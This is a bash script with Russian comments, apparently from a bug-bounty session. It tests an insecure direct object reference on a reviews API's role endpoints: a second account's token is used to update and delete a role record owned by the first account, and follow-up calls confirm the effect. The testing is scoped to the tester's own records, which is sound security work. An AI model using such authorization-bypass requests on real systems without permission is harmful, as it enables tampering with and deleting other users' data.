#!/usr/bin/env bash
# step14_role_idor2.sh — Шаг 14: IDOR-write/delete по int-ID записи роли.
#
# Контекст: add-role создал ДВЕ мои записи (owner_id=44021) с user_id=null:
#   id=4245, id=4246  (role_id=4, firm_ids=[96978], active=false)
# Они не видны в role-users (user_id=null => "сирота"), но это РЕАЛЬНЫЕ записи
# в моём тенанте с известным int-ID. Идеальная мишень для IDOR.
#
# План:
#   C1  ACC1 delete-role?id=4246            -> контроль: владелец МОЖЕТ удалить свою запись
#   A1  ACC2 update-role?id=4245 role=2     -> IDOR-write на чужую (мою) запись
#   A2  ACC2 delete-role?id=4245            -> IDOR-delete на чужую (мою) запись
#   V1  ACC1 delete-role?id=4245            -> если 400 "нет такой" => A2 сработал
#   V2  ACC1 update-role?id=4245            -> если 400 "нет такой" => подтверждение
#
# Существующая роль id=4160 (сторонний user 44052) НЕ ТРОГАЕТСЯ.
# Usage: bash _tools/step14_role_idor2.sh -> _session/_tmp/step14_idor2.txt
set -u
cd "$(dirname "$0")/.." || exit 1
. _tools/envload.sh
H_BB="${BB_HEADER:-X-Bug-Bounty: Al_x_Pv}"
API="${API_BASE:-https://myreviews.dev/v1}"
OUT="_session/_tmp/step14_idor2.txt"; : > "$OUT"
log(){ echo "$@" | tee -a "$OUT"; }

T1="$MR_ACC1_JWT"; T2="$MR_ACC2_JWT"
R_CLEAN=4246      # моя запись для контроля+чистки
R_TARGET=4245     # моя запись — мишень атаки
OWN_FIRM=96978

call(){ # call <token> <label> <method> <url-path>
  local tok="$1" lab="$2" m="$3" path="$4"
  printf -- '  %-54s ' "$lab"
  local args=(-s -m 50 -g -X "$m" -H "Authorization: Bearer $tok" -H "$H_BB")
  if [ "$m" = "POST" ]; then args+=(-F "UserRole[role_id]=2" -F "UserRole[firm_ids][]=$OWN_FIRM"); fi
  curl "${args[@]}" "$API/$path" -o /tmp/r2.json -w 'http=%{http_code} '
  python3 -c "
import json
try:
    d=json.load(open('/tmp/r2.json'))
    print(str(d.get('message'))[:80],'|',str(d.get('data'))[:110])
except Exception:
    print(open('/tmp/r2.json',encoding='utf-8',errors='replace').read()[:150])
" | tee -a "$OUT"
  sleep 1.5
}

log "=== STEP14 ROLE IDOR-2 $(date -Is) ==="
log "мои записи: control=$R_CLEAN  target=$R_TARGET  (owner_id=44021, ACC1)"
log "в роли 4160 (сторонний 44052) НЕ ЛЕЗЕМ"
log ""
log "### C1. КОНТРОЛЬ: ACC1 удаляет СВОЮ запись $R_CLEAN"
call "$T1" "ACC1 delete-role?id=$R_CLEAN"  POST "user/delete-role?id=$R_CLEAN"
log ""
log "### A1. IDOR-WRITE: ACC2 update-role?id=$R_TARGET (моя запись) -> role 2"
call "$T2" "ACC2 update-role?id=$R_TARGET" POST "user/update-role?id=$R_TARGET"
log ""
log "### A2. IDOR-DELETE: ACC2 delete-role?id=$R_TARGET (моя запись)"
call "$T2" "ACC2 delete-role?id=$R_TARGET" POST "user/delete-role?id=$R_TARGET"
log ""
log "### V1. ПРОВЕРКА ЭФФЕКТА: ACC1 удаляет ту же запись"
call "$T1" "ACC1 delete-role?id=$R_TARGET" POST "user/delete-role?id=$R_TARGET"
log ""
log "### V2. контрольный повтор (идемпотентность ответа)"
call "$T1" "ACC1 delete-role?id=$R_TARGET (повтор)" POST "user/delete-role?id=$R_TARGET"
log ""
log "### ФИНАЛ: список ролей (должна остаться только 4160 — сторонняя)"
curl -s -m 40 -H "Authorization: Bearer $T1" -H "$H_BB" "$API/user/role-users" -o /tmp/rf.json
python3 -c "
import json
d=json.load(open('/tmp/rf.json'))
for u in (d.get('data') or []):
    for r in (u.get('roles') or []):
        print(f\"    role_id={r.get('id')} user={r.get('user_id')} role={r.get('role_id')}\")
" | tee -a "$OUT"
log ""
log "ИНТЕРПРЕТАЦИЯ:"
log "  A1/A2 = 403                     -> ownership на ролях есть (закрыто)"
log "  A1/A2 = 200 + V1 = 400 нет такой -> IDOR подтверждён"
log "=== END $(date -Is) ==="
